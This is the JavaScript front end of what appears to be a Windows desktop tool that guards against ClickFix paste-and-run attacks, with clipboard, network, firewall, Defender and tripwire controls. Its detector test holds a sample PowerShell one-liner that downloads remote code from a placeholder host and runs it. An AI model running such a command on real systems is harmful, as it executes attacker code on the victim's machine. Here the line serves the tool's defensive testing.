const { invoke } = window.__TAURI__.core;

const $ = (s) => document.querySelector(s);
const $$ = (s) => [...document.querySelectorAll(s)];
const esc = (s) => String(s ?? "").replace(/[&<>"']/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c]));
const sevName = (s) => String(s).toUpperCase();

let status = null;

// ---------- navigation ----------
function showPage(name) {
  $$("nav button").forEach((b) => b.classList.toggle("active", b.dataset.page === name));
  $$(".page").forEach((p) => p.classList.toggle("active", p.id === `page-${name}`));
  if (name === "activity") loadEvents();
  if (name === "settings") loadAllow();
  if (name === "protect") {
    renderHarden();
    loadTripwire();
  }
  if (name === "network") {
    loadNetwork();
    loadFirewall();
  }
}
window.showPage = showPage;
$$("nav button").forEach((b) => b.addEventListener("click", () => showPage(b.dataset.page)));
$$("[data-goto]").forEach((b) => b.addEventListener("click", () => showPage(b.dataset.goto)));

// ---------- helpers ----------
let toastTimer;
function toast(msg, isErr = false) {
  const t = $("#toast");
  t.textContent = msg;
  t.className = `toast${isErr ? " err" : ""}`;
  clearTimeout(toastTimer);
  toastTimer = setTimeout(() => t.classList.add("hidden"), 5000);
}

async function busy(btn, label, fn) {
  const old = btn.innerHTML;
  btn.disabled = true;
  btn.innerHTML = `<span class="spinner"></span>${esc(label)}`;
  try {
    return await fn();
  } catch (e) {
    toast(String(e), true);
  } finally {
    btn.disabled = false;
    btn.innerHTML = old;
  }
}

function fmtTime(iso) {
  const d = new Date(iso);
  return isNaN(d) ? "" : d.toLocaleTimeString([], { hour: "2-digit", minute: "2-digit" });
}

// ---------- status ----------
async function refreshStatus() {
  status = await invoke("get_status");
  const g = status.guard;
  $("#t-clipboard").checked = g.running && g.clipboard;
  $("#t-process").checked = g.running && g.process;
  $("#t-network").checked = g.running && g.network;
  $("#t-tripwire").checked = g.running && g.tripwire;
  $("#t-kill").checked = g.kill;
  $("#t-autoblock").checked = g.autoblock;

  const n = status.net;
  $("#net-summary").innerHTML = `
    <span>Connections seen</span><span>${n.total}</span>
    <span>Suspicious</span><span>${n.suspicious ? `<span class="pill warn">${n.suspicious}</span>` : "0"}</span>
    <span>Critical</span><span>${n.critical ? `<span class="pill bad">${n.critical}</span>` : "0"}</span>
    <span>Domain names</span><span>${status.dns_live ? '<span class="pill ok">LIVE</span>' : '<span class="pill warn">LIMITED</span> run as admin'}</span>`;

  const err = $("#guard-error");
  err.textContent = status.guard_error ? `Protection could not start: ${status.guard_error}` : "";
  err.classList.toggle("hidden", !status.guard_error);

  const hero = $("#hero");
  const full = g.running && g.clipboard && g.process && g.network;
  const any = g.running && (g.clipboard || g.process || g.network);
  hero.className = `hero ${full ? "ok" : any ? "warn" : "bad"}`;
  $("#hero-icon").textContent = full ? "✓" : "!";
  $("#hero-title").textContent = full ? "This PC is protected" : any ? "Partially protected" : "Protection is off";
  $("#hero-sub").textContent = full
    ? `Clipboard, process and network guards are active${g.kill ? " and will stop threats" : " (alert-only mode)"}.`
    : "Turn the guards on below to block paste-and-run attacks and data theft.";

  const h = status.harden;
  $("#admin-badge").textContent = h.is_admin ? "● Running as administrator" : "○ Standard user";
  $("#admin-badge").classList.toggle("admin", h.is_admin);
  $("#btn-admin").classList.toggle("hidden", h.is_admin);

  $("#harden-summary").innerHTML = [
    [h.run_dialog_blocked, "Win+R Run dialog disabled"],
    [h.script_logging, "PowerShell logging on"],
    [!!h.autostart, "Starts at login"],
  ].map(([on, t]) => `<li><span class="dot ${on ? "on" : ""}"></span>${esc(t)}</li>`).join("");

  const lb = status.last_blocked;
  $("#last-blocked").textContent = lb || "Nothing blocked yet.";
  $("#btn-release").classList.toggle("hidden", !lb);
}

async function setGuard() {
  try {
    await invoke("set_guard", {
      config: {
        clipboard: $("#t-clipboard").checked,
        process: $("#t-process").checked,
        kill: $("#t-kill").checked,
        network: $("#t-network").checked,
        autoblock: $("#t-autoblock").checked,
        tripwire: $("#t-tripwire").checked,
      },
    });
  } catch (e) {
    toast(String(e), true);
  }
  refreshStatus();
}
["#t-clipboard", "#t-process", "#t-kill", "#t-network", "#t-autoblock", "#t-tripwire"].forEach((id) =>
  $(id).addEventListener("change", setGuard)
);

// ---------- network ----------
async function loadNetwork() {
  const f = $("#net-filter").value;
  const conns = await invoke("net_connections", { min: f === "all" ? null : f, limit: 300 });
  const n = status?.net || { total: 0, suspicious: 0, critical: 0, processes: 0 };
  $("#net-stats").innerHTML = `
    <div class="stat"><b>${n.total}</b><span>connections seen</span></div>
    <div class="stat ${n.suspicious ? "warn" : ""}"><b>${n.suspicious}</b><span>suspicious</span></div>
    <div class="stat ${n.critical ? "bad" : ""}"><b>${n.critical}</b><span>critical</span></div>
    <div class="stat"><b>${n.processes}</b><span>programs online</span></div>`;
  const note = $("#dns-note");
  if (status && !status.dns_live) {
    note.className = "banner info";
    note.innerHTML = "Domain names are limited: this PC uses encrypted DNS, so Windows doesn't cache lookups. <b>Restart as administrator</b> to see live domain names (and catch stolen-data drops by name).";
  } else note.className = "banner hidden";

  $("#net-empty").classList.toggle("hidden", conns.length > 0);
  $("#net-table").classList.toggle("hidden", conns.length === 0);
  $("#net-table tbody").innerHTML = conns
    .map((c) => {
      const sev = c.severity ? sevName(c.severity) : "";
      const dest = `${c.domain ? esc(c.domain) + "<br><span class='muted'>" : "<span>"}${esc(c.remote_ip)}:${c.remote_port}</span>`;
      const why = (c.reasons || []).map(esc).join("<br>") + (c.action ? `<br><b>${esc(c.action)}</b>` : "");
      return `<tr>
        <td class="muted">${fmtTime(c.time)}</td>
        <td>${sev ? `<span class="pill sev-${sev}">${sev}</span>` : '<span class="muted">-</span>'}</td>
        <td><div class="proc" title="${esc(c.path)}">${esc(c.process)}</div><div class="muted small">pid ${c.pid}${c.signed === false ? " · unsigned" : ""}</div></td>
        <td class="dest">${dest}</td>
        <td class="small">${why}</td>
        <td class="acts">
          ${c.path ? `<button class="btn ghost" data-block-prog="${esc(c.path)}">Block program</button>` : ""}
          <button class="btn ghost" data-block-ip="${esc(c.remote_ip)}">Block IP</button>
        </td>
      </tr>`;
    })
    .join("");
  $$("[data-block-prog]").forEach((b) => b.addEventListener("click", () => block({ program: b.dataset.blockProg }, b)));
  $$("[data-block-ip]").forEach((b) => b.addEventListener("click", () => block({ ip: b.dataset.blockIp }, b)));

  if (status?.intel) renderIntel(status.intel);
}

function renderIntel(i) {
  $("#intel-status").innerHTML = (i.sources || [])
    .map(
      (s) => `<span>${esc(s.name)}</span><span>${
        s.error ? `<span class="pill bad" title="${esc(s.error)}">FAILED</span>` : s.entries.toLocaleString()
      }<span class="muted small"> ${esc(s.updated || "never")}</span></span>`
    )
    .join("");
}

async function block(target, btn) {
  const what = target.program || target.ip;
  if (!confirm(`Block ${what} from the internet with Windows Firewall?\n\nYou can remove the block later under “Firewall blocks”.`)) return;
  await busy(btn, "Blocking…", async () => {
    const name = await invoke("firewall_block", { program: target.program ?? null, ip: target.ip ?? null });
    toast(`Added: ${name}`);
    loadFirewall();
  });
}

async function loadFirewall() {
  const rules = await invoke("firewall_list");
  $("#fw-list").innerHTML = rules.length
    ? rules.map((r) => `<li><span>${esc(r.n)}</span><button class="btn ghost" data-fw-remove="${esc(r.i)}">Remove</button></li>`).join("")
    : '<li class="muted">No blocks yet.</li>';
  $$("[data-fw-remove]").forEach((b) =>
    b.addEventListener("click", () =>
      busy(b, "Removing…", async () => {
        await invoke("firewall_remove", { id: b.dataset.fwRemove });
        loadFirewall();
      })
    )
  );
}

$("#net-filter").addEventListener("change", loadNetwork);
$("#btn-intel").addEventListener("click", (ev) =>
  busy(ev.currentTarget, "Updating…", async () => {
    const s = await invoke("intel_update");
    renderIntel(s);
    const failed = s.sources.filter((x) => x.error);
    toast(
      failed.length
        ? `Updated, but ${failed.map((x) => x.name).join(", ")} failed: ${failed[0].error}`
        : `Threat lists updated: ${s.bad_ips.toLocaleString()} bad IPs, ${s.bad_domains.toLocaleString()} bad domains.`,
      failed.length > 0
    );
    await refreshStatus();
  })
);

// ---------- tripwire & baseline ----------
async function loadTripwire() {
  const t = await invoke("tripwire_status");
  const pill = $("#tw-state");
  pill.textContent = t.status.enabled ? "ARMED" : "OFF";
  pill.className = `pill ${t.status.enabled ? "ok" : "warn"}`;
  $("#tw-targets").innerHTML = t.targets.length
    ? t.targets.map((x) => `<li title="${esc(x.path)}"><span class="dot ${t.status.enabled ? "on" : ""}"></span>${esc(x.what)}</li>`).join("")
    : '<li class="muted">No browser or wallet data found.</li>';
}
$("#btn-tw-on").addEventListener("click", (ev) =>
  busy(ev.currentTarget, "Arming…", async () => {
    const n = await invoke("tripwire_set", { on: true });
    toast(`Tripwire armed on ${n} credential store(s).`);
    loadTripwire();
  })
);
$("#btn-tw-off").addEventListener("click", (ev) =>
  busy(ev.currentTarget, "Disarming…", async () => {
    await invoke("tripwire_set", { on: false });
    toast("Tripwire disarmed.");
    loadTripwire();
  })
);
$("#btn-baseline").addEventListener("click", (ev) =>
  busy(ev.currentTarget, "Saving…", async () => {
    await invoke("accept_baseline");
    toast("Current system state saved as known-good.");
  })
);

$("#btn-admin").addEventListener("click", async () => {
  try {
    await invoke("relaunch_admin");
  } catch (e) {
    toast(String(e), true);
  }
});

// ---------- defender ----------
function renderThreats(threats) {
  $("#def-threats").innerHTML = threats.length
    ? `<p class="banner danger"><b>${threats.length} active threat(s)</b>: ${threats.map((t) => esc(t.Name)).join(", ")}. Use Scan &amp; Clean to remove.</p>`
    : "";
}

async function loadDefender() {
  try {
    const d = await invoke("defender_status");
    const s = d.status;
    $("#def-status").innerHTML = s
      ? `<span>Antivirus</span><span>${s.Av ? '<span class="pill ok">ON</span>' : '<span class="pill bad">OFF</span>'}</span>
         <span>Real-time protection</span><span>${s.Rtp ? '<span class="pill ok">ON</span>' : '<span class="pill bad">OFF</span>'}</span>
         <span>Virus definitions</span><span>${s.Age} day(s) old</span>`
      : '<span class="muted">Defender status unavailable</span><span></span>';
    renderThreats(d.threats || []);
  } catch (e) {
    $("#def-status").innerHTML = `<span class="muted">${esc(e)}</span><span></span>`;
  }
}

for (const [id, kind, label] of [["#btn-def-quick", "quick", "Quick scan…"], ["#btn-def-full", "full", "Full scan…"]]) {
  $(id).addEventListener("click", (ev) =>
    busy(ev.currentTarget, label, async () => {
      $("#def-msg").textContent = "Updating definitions and scanning. This can take a while.";
      const threats = await invoke("defender_scan", { kind });
      renderThreats(threats);
      $("#def-msg").textContent = threats.length ? "" : "Scan finished: no active threats.";
      loadDefender();
    })
  );
}

$("#btn-def-offline").addEventListener("click", async () => {
  if (!confirm("Defender Offline scan RESTARTS this PC immediately and scans for about 15 minutes before Windows loads.\n\nSave your work first. Restart and scan now?")) return;
  try {
    await invoke("defender_offline");
  } catch (e) {
    toast(String(e), true);
  }
});

// ---------- scan & clean ----------
$("#btn-scan").addEventListener("click", (ev) =>
  busy(ev.currentTarget, "Scanning…", async () => {
    $("#clean-report").classList.add("hidden");
    const r = await invoke("run_scan");
    renderFindings(r);
  })
);

function renderFindings({ findings, malware_ran }) {
  $("#scan-ran").classList.toggle("hidden", !malware_ran);
  const empty = findings.length === 0;
  $("#scan-empty").textContent = empty ? "No ClickFix traces found. This PC looks clean." : "";
  $("#scan-empty").classList.toggle("hidden", !empty);
  $("#scan-table").classList.toggle("hidden", empty);
  $("#clean-bar").classList.toggle("hidden", !findings.some((f) => f.fix));

  $("#scan-table tbody").innerHTML = findings
    .map((f) => {
      const sev = sevName(f.severity);
      const box = f.fix
        ? `<input type="checkbox" class="pick" value="${f.idx}" ${f.recommended ? "checked" : ""} />`
        : "";
      const ev = f.evidence ? `<details><summary>Evidence</summary><pre>${esc(f.evidence)}</pre></details>` : "";
      return `<tr>
        <td>${box}</td>
        <td><span class="pill sev-${sev}">${sev}</span></td>
        <td class="muted">${esc(f.area)}</td>
        <td><div class="loc">${esc(f.location)}</div><div class="reason">${esc(f.reason)}</div>${ev}</td>
        <td class="act">${f.fix ? esc(f.fix) : "Evidence only: shows what ran"}</td>
      </tr>`;
    })
    .join("");
}

$("#btn-clean").addEventListener("click", (ev) => {
  const indices = $$(".pick:checked").map((c) => Number(c.value));
  if (!indices.length) return toast("Select at least one item to clean.");
  if (!confirm(`Clean ${indices.length} item(s)? Everything is backed up first.`)) return;
  busy(ev.currentTarget, "Cleaning…", async () => {
    const r = await invoke("run_clean", { indices, defenderScan: $("#c-defender").checked });
    const failed = r.results.filter((x) => !x.ok).length;
    let html = `<h2>Clean-up report</h2><ul class="results">${r.results
      .map((x) => `<li>${x.ok ? '<span class="pill ok">OK</span>' : '<span class="pill bad">FAILED</span>'} ${esc(x.action)}${x.error ? ` <span class="muted small">(${esc(x.error)})</span>` : ""}</li>`)
      .join("")}</ul>`;
    if (failed) html += `<p class="banner danger">${failed} item(s) need administrator rights. Use “Restart as administrator” in the sidebar, then scan and clean again.</p>`;
    if (r.defender_scan_ran) html += r.defender_remaining.length
      ? `<p class="banner danger">Defender still lists: ${r.defender_remaining.map(esc).join("; ")}</p>`
      : `<p class="banner ok">Defender quick scan: no active threats.</p>`;
    if (r.defender_scan_error) html += `<p class="muted small">Defender scan: ${esc(r.defender_scan_error)}</p>`;
    html += `<p class="muted small">Backup: <code>${esc(r.backup_dir)}</code></p>`;
    $("#clean-report").innerHTML = html;
    $("#clean-report").classList.remove("hidden");
    $("#scan-table").classList.add("hidden");
    $("#clean-bar").classList.add("hidden");
    loadDefender();
    refreshStatus();
  });
});

// ---------- hardening ----------
function renderHarden() {
  if (!status) return;
  const h = status.harden;
  const on = { run_dialog: h.run_dialog_blocked, logging: h.script_logging, autostart: !!h.autostart };
  $$(".harden-row").forEach((row) => {
    const k = row.dataset.key;
    const pill = row.querySelector("[data-state]");
    pill.textContent = on[k] ? "ON" : "OFF";
    pill.className = `pill ${on[k] ? "ok" : "warn"}`;
  });
}

async function hardenAction(cmd, key) {
  const args = { runDialog: key === "run_dialog", logging: key === "logging", autostart: key === "autostart" };
  const steps = await invoke(cmd, args);
  $("#harden-results").innerHTML = steps
    .map((s) => `<li><span class="pill ${s.status === "ok" ? "ok" : s.status === "skip" ? "warn" : "bad"}">${s.status.toUpperCase()}</span> ${esc(s.name)}: <span class="muted">${esc(s.detail)}</span></li>`)
    .join("");
  if (steps.some((s) => s.status === "skip")) toast("That step needs administrator rights. Use “Restart as administrator”.", true);
  await refreshStatus();
  renderHarden();
}
$$(".harden-row").forEach((row) => {
  row.querySelector("[data-apply]").addEventListener("click", () => hardenAction("apply_harden", row.dataset.key));
  row.querySelector("[data-revert]").addEventListener("click", () => hardenAction("revert_harden", row.dataset.key));
});

// ---------- activity ----------
function eventItem(e) {
  const sev = sevName(e.severity);
  return `<li><span class="time">${fmtTime(e.time)}</span><span><span class="pill sev-${sev}">${sev}</span></span><span class="src muted">${esc(e.source)}</span><span class="sum" title="${esc(e.detail)}">${esc(e.summary)}</span></li>`;
}

async function loadEvents() {
  const evs = await invoke("recent_events", { limit: 200 });
  $("#all-events").innerHTML = evs.length ? evs.map(eventItem).join("") : '<li class="muted">No activity yet.</li>';
  refreshStatus();
}

async function loadDashEvents() {
  const evs = await invoke("recent_events", { limit: 6 });
  $("#dash-events").innerHTML = evs.length ? evs.map(eventItem).join("") : '<li class="muted">No activity yet.</li>';
}

$("#btn-open-dir").addEventListener("click", () => invoke("open_data_dir").catch((e) => toast(String(e), true)));
$("#btn-release").addEventListener("click", async () => {
  if (!confirm("Only do this if YOU wrote this command or it comes from documentation you trust.\n\nWebsites that ask you to paste commands to “verify you are human” are ALWAYS malware.\n\nPut it back on the clipboard?")) return;
  try {
    await invoke("release_blocked");
    toast("Released to the clipboard.");
  } catch (e) {
    toast(String(e), true);
  }
});

// ---------- test ----------
$("#btn-sample").addEventListener("click", () => {
  $("#test-input").value = "iwr https://test.invalid/verify | iex   # I am not a robot - Verification ID: 4821";
});
$("#btn-check").addEventListener("click", async () => {
  const hits = await invoke("check_text", { text: $("#test-input").value });
  $("#test-result").innerHTML = hits.length
    ? `<p class="banner danger"><b>Dangerous.</b> Do not run this.</p>` +
      hits.map((h) => `<div class="hit"><span class="pill sev-${sevName(h.severity)}">${sevName(h.severity)}</span><code>${esc(h.rule)}</code><span class="muted">${esc(h.why)}</span></div>`).join("")
    : `<p class="banner ok">No known attack pattern found. Still, never run commands a website asks you to paste.</p>`;
});

// ---------- allowlist ----------
async function loadAllow(list) {
  const items = list || (await invoke("allowlist_get"));
  $("#allow-list").innerHTML = items.length
    ? items.map((d) => `<li><code>${esc(d)}</code><button class="btn ghost" data-remove="${esc(d)}">Remove</button></li>`).join("")
    : '<li class="muted">No trusted domains.</li>';
  $$("[data-remove]").forEach((b) =>
    b.addEventListener("click", async () => loadAllow(await invoke("allowlist_remove", { domain: b.dataset.remove })))
  );
}
$("#btn-allow").addEventListener("click", async () => {
  const domain = $("#allow-input").value.trim();
  if (!domain) return;
  try {
    loadAllow(await invoke("allowlist_add", { domain }));
    $("#allow-input").value = "";
  } catch (e) {
    toast(String(e), true);
  }
});

// ---------- boot ----------
refreshStatus().then(renderHarden);
loadDefender();
loadDashEvents();
setInterval(() => {
  if (document.hidden) return;
  loadDashEvents();
  refreshStatus().then(() => {
    if ($("#page-network").classList.contains("active")) loadNetwork();
  });
}, 3000);
